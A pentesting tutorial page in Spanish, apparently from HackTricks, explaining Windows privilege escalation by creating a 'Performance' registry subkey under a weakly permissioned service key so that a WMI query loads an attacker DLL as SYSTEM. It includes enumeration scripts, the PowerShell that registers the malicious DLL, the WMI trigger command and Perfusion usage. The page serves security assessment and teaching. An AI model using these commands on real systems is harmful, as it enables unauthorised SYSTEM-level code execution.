# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>Permiso AppendData/AddSubdirectory sobre el registro de servicios

{{#include ../../banners/hacktricks-training.md}}

**La publicación original está en** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>Resumen

Si solo tienes **`Create Subkey`** / **`AppendData/AddSubdirectory`** en una clave del registro de servicios, sigue siendo una buena pista de escalada de privilegios. Normalmente **no puedes** sobrescribir directamente `ImagePath`, `ServiceDll` ni otros valores existentes, pero quizá puedas crear una clave secundaria **`Performance`** dentro de:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- Cualquier otra clave **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** en la que tu token tenga **`KEY_CREATE_SUB_KEY`**

El truco está en que Windows sigue admitiendo el modelo de registro heredado **PerfLib V1** . Si un servicio tiene una subclave **`Performance`** , Windows puede cargar una DLL desde allí cuando un consumidor de contadores de rendimiento solicita datos.

Según la documentación de Microsoft, el registro mínimo es:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

Así que la conclusión ofensiva es: **no descartes un hallazgo en el registro de servicios solo porque obtuviste `CreateSubKey` en lugar de `SetValue`**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>Por qué esto basta para ejecutar código

La subclave `Performance` normalmente **no** existe de forma predeterminada en estos servicios, así que **`KEY_CREATE_SUB_KEY`** es el permiso que necesitas. Una vez que existe la clave y contiene `Library`/`Open`/`Collect`/`Close`, cualquier **consumidor de contadores de rendimiento** puede provocar la carga de la DLL.<sup>[[3]](#references)</sup>

Algunos detalles importantes:

- El valor **`Library`** puede apuntar a una **ruta completa de DLL**.
- La DLL debe exportar **`OpenPerfData`**, **`CollectPerfData`** y **`ClosePerfData`** , y devolver `ERROR_SUCCESS`.
- El código se ejecuta en el **contexto del consumidor**, **no necesariamente en el propio proceso del servicio vulnerable**.
- En el caso clásico de `RpcEptMapper` / `Dnscache`, una **consulta de rendimiento de WMI** puede hacer que **`wmiprvse.exe`** cargue la DLL como **`NT AUTHORITY\SYSTEM`**.

Por eso es fácil pasar por alto este permiso durante la evaluación: la clave principal del servicio no es «completamente modificable», pero aun así se puede aprovechar.

## <span class="translation-source-anchor" id="quick-enumeration"></span>Enumeración rápida

Comprobación manual puntual con **AccessChk**:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

Ejemplo de PowerShell para buscar principales con pocos privilegios que tengan **`CreateSubKey`** en claves de servicios:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

Herramientas útiles:

- **PrivescCheck**: `Get-ModifiableRegistryPath` se creó específicamente para detectar esta clase de problema.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: automatiza la instalación de DLL, el registro de `Performance`, la activación de WMI, la duplicación de tokens y la limpieza en objetivos vulnerables heredados (por ejemplo: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>Flujo de explotación

Crea la subclave `Performance` y rellena los valores necesarios:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

A continuación, activa un consumidor de rendimiento **con privilegios** . Un ejemplo clásico es una consulta WMI sobre las clases `Win32_Perf*`:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

Notas operativas:

- Iniciar **`perfmon.exe`** resulta útil para verificar que el registro del contador es correcto, pero normalmente solo carga la DLL en **tu propio contexto de usuario**.
- Para conseguir una elevación real de privilegios (LPE), activa un consumidor **con privilegios** , como **WMI**.
- Si escribes tu propio exploit, iniciar `cmd.exe` directamente desde dentro de la DLL suele dejarte con un shell en la **sesión 0**. `Perfusion` lo resuelve duplicando el token con privilegios en un proceso que se creó en estado suspendido dentro de la sesión del atacante.<sup>[[4]](#references)</sup>
- Haz coincidir la arquitectura de la DLL con la del consumidor de destino (**x64 en sistemas x64**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>Notas de versión y novedades recientes

Históricamente, las claves débiles integradas eran:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` y `Dnscache`
- **Windows 8 / Servidor Windows 2012**: `RpcEptMapper`

`Perfusion` señala que las actualizaciones de **abril de 2021** eliminaron la vía de explotación sencilla en **Windows 8 / Windows Server 2012** actualizados, mientras que **Windows 7 / Windows Server 2008 R2** seguía siendo vulnerable a través de **`Dnscache`**.<sup>[[4]](#references)</sup>

Este primitivo **no es solo histórico**. En **enero de 2025**, Microsoft corrigió un problema relacionado de AD DS por el que los miembros de **`Network Configuration Operators`** podían crear subclaves bajo **`Dnscache`** y **`NetBT`**, y la misma idea de **registro de DLL de contadores de rendimiento** podía reutilizarse para obtener acceso como **SYSTEM** en los sistemas compatibles.<sup>[[2]](#references)</sup>

Así que la lección actual es general: siempre que una entidad con pocos privilegios tenga **`CreateSubKey`** en **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`**, comprueba si basta con una subclave **`Performance`** antes de descartar el hallazgo.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft Learn: creación de la clave de rendimiento de la aplicación](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP: vulnerabilidad de elevación de privilegios en Active Directory Domain Services (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n: permisos inseguros del Registro en el servicio Windows RpcEptMapper (EoP)](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n: Perfusion (exploit para la vulnerabilidad de permisos de la clave del Registro RpcEptMapper)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
